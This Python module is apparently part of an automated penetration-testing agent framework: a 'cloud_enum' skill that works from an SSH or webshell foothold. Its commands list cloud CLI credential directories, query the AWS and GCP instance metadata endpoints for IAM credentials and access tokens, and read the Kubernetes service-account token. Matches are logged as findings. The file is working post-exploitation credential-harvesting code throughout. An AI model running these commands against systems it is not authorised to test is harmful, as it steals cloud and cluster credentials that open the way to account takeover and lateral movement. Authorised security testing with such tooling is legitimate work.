#!/usr/bin/env python3
"""
Cloud enumeration skill.

From a foothold (SSH/webshell), looks for cloud credentials and metadata
services: AWS/GCP/Azure env vars, CLI credential files, instance metadata
(IMDS), and Kubernetes service-account tokens.
"""
from __future__ import annotations

import re
from typing import Any, Dict, List, Optional

from ..planner import Context, Skill
from ..protocol import Result

CHECKS: List[Dict[str, str]] = [
    {"label": "cloud_env", "cmd": "env | grep -iE 'aws_|azure_|arm_|google_|gcloud_|kube' | sed 's/=.*/=***/'"},
    {"label": "cloud_files", "cmd": "ls -la ~/.aws ~/.azure ~/.config/gcloud ~/.kube 2>/dev/null | head -25"},
    {"label": "imds_aws", "cmd": "curl -s --max-time 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null | head -3"},
    {"label": "imds_gcp", "cmd": "curl -s --max-time 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token 2>/dev/null | head -c 200"},
    {"label": "k8s_token", "cmd": "ls -la /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null; head -c 100 /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null"},
]

SIGNAL_RE = re.compile(r"(aws_access_key_id|aws_secret_access_key|AccessKeyId|SecretAccessKey|Token|client_id|client_secret|serviceaccount|credentials)", re.IGNORECASE)


class CloudEnumSkill(Skill):
    name = "cloud_enum"
    description = "Hunt for cloud credentials, metadata services and k8s tokens."
    max_steps = len(CHECKS)

    def __init__(self):
        self._i = 0

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if not ctx.fact("ssh_target") or self._i >= len(CHECKS):
            return None
        return {"tool": "ssh_exec", "target": ctx.target, "params": {"cmd": CHECKS[self._i]["cmd"]}}

    def observe(self, ctx: Context, result: Result) -> None:
        label = CHECKS[self._i]["label"]
        text = result.data.get("text", "") or ""
        if result.status == "success":
            ctx.set_fact(f"cloud_{label}", text[:800], source=self.name)
            if SIGNAL_RE.search(text) and "No such file" not in text and not text.strip().startswith("total 0"):
                ctx.validator.add(
                    title=f"cloud: credential material exposed ({label})",
                    evidence=text[:800],
                    proof_level=2,
                )
                existing = ctx.facts.get("cloud_signals") or []
                ctx.set_fact("cloud_signals", existing + [label], source=self.name)
        self._i += 1

    def done(self, ctx: Context) -> bool:
        return self._i >= len(CHECKS) or not ctx.fact("ssh_target")
